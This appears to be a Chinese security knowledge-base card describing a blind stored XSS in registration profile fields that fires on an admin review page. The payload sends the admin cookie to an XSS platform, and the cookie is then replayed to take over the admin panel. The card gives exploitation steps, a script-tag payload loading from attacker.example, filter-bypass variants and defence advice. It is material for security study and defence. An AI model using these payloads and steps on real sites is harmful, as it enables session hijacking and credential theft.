---
id: web-generic-xss-profile-review-blind-cookie-replay-admin
title: 注册资料存储型 XSS 盲打管理员审核页：外带含凭据的 Cookie 并重放接管后台
type: scenario
domain: web
path: web/generic/xss
technique: profile-review-blind-xss-cookie-replay
tags:
- web
- xss
- stored-xss
- blind-xss
- admin-panel
- cookie-theft
- profile
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:35:06+08:00'
  notes: 已对照原文与16张图片核对：资料字段存储型XSS盲打审核、XSS平台回传含UserName/UserID/user_password/SpecialItemID的Cookie、EditThisCookie重放进后台均与截图一致；原文未标注产品与版本
url: /docs/web/generic/xss/web-generic-xss-profile-review-blind-cookie-replay-admin/
draft: false
kb_aliases:
- 资料审核盲打 XSS
- 注册资料打管理员 Cookie
- XSS 外带后台 Cookie 重放
- 审核页存储型 XSS
---

## 一句话结论

可注册平台的个人信息（姓名、联系地址等）入库和后台审核页渲染都未编码，攻击者提交存储型 XSS 后等待管理员审核资料时触发，XSS 平台收到管理员 Cookie（其中含 UserName/UserID/user_password 等字段），用浏览器插件替换 Cookie 即可重放会话进入管理员后台。

## 原理

- 注册后的个人信息表单存在多个自由文本字段（姓名、联系地址等），保存时服务端未过滤、审核页渲染时也未做 HTML 实体编码，属于「入库未过滤 + 出库未编码」的典型存储型 XSS。
- 业务上资料提交后进入「待审核」状态，管理员必须打开该用户的资料页查看内容，这使只影响自己的输出点变成面向高权限用户的盲打入口。
- 本例使用 XSS 平台托管载荷，管理员浏览器打开审核页即执行外链脚本，平台把 `document.cookie`、`location`、`HTTP_USER_AGENT` 等回传；截图中回传的 Cookie 直接包含 `UserName`、`UserID`、`user_password`、`SpecialItemID` 等字段（该 CMS 把登录凭据一并写进 Cookie）。
- 攻击者用 EditThisCookie 等插件把捕获的 Cookie 写入自己的浏览器，重放管理员会话进入后台。原文还提到借助同源策略/同主域 Cookie 共享访问到完整后台功能。
- 危害完整：从普通注册用户到管理员会话接管，且凭据字段可能直接可读或可复用。

## 触发条件

- 平台开放注册，注册用户可编辑个人信息自由文本字段。
- 字段入库与审核页输出均未编码（保存后自己查看即弹窗可先自证）。
- 资料提交后需管理员审核，且审核页与登录后台同源（或同主域共享 Cookie）。
- 管理员会话 Cookie 非 HttpOnly，或 Cookie 中直接携带可重放的凭据字段。

## 利用步骤

1. 用 Google 语法 `site:子域名 intitle:注册/登录/系统` 定位可注册入口并注册账号。
2. 在个人信息字段填入测试载荷（如 `</p></span><script src=http://xss-platform/xxx></script>`、`alert(1)//`），保存后确认进入待审核状态。
3. 把载荷换成 XSS 平台的外链脚本，等待管理员审核资料时触发；平台回传 Cookie、UA、来源页等信息。
4. 从回传数据中提取管理员 Cookie（本例含 UserName/UserID/user_password/SpecialItemID），用 EditThisCookie 写入本机浏览器。
5. 访问后台地址，凭重放的 Cookie 获得管理员权限；随后可继续寻找上传、SQL 控制台等高危功能扩大战果。

## PoC

资料字段中的载荷形态（原文验证）：

```html
</p></span><script src=http://attacker.example:8080/Ei></script>
alert(1)//
```

XSS 平台回传的管理员 Cookie 形态（截图字段，值已脱敏）：

```text
PAS CMS: UserName=<admin>; UserID=<id>; user_password=<credential>; SpecialItemID=<id>
```

无独立 PoC 脚本；重放步骤为浏览器插件替换 Cookie 后直接访问后台。

## 变体与关联

- 关联：[[web-generic-xss-profile-workexperience-admin-review-stored]]（个人资料工作经历字段、管理员审核项目申请触发；本卡为注册基本信息字段、资料审核触发，且实际外带并重放了管理员 Cookie）。
- 关联：[[web-generic-xss-admin-blind-stored-registration]]（注册字段写入后台用户列表的盲打 XSS，受害者页面不同）。
- 变体：字段过滤时可改用 `<img src=x onerror>`、SVG、属性逃逸；Cookie 为 HttpOnly 时改为在页面上下文调用后台接口完成审核、改密、加管理员等操作。
- 边界：审核页对输出编码、管理员 Cookie 设 HttpOnly 且无同源高危接口、或审核流程不展示用户输入时，链条不成立。

## 检测与防御

- 检测：个人信息字段出现 `<script`、`onerror`、外链域名；管理员账号出现异常 IP/UA 的会话；审核页加载第三方脚本。
- 防御：输出按上下文做 HTML 实体编码；富文本使用白名单过滤；管理员 Cookie 设置 HttpOnly + Secure + SameSite；后台与前台分域，避免 Cookie 跨子域共享。
- 加固：后台敏感操作加二次验证；对审核页面启用 CSP，禁止内联与未授权外链脚本。
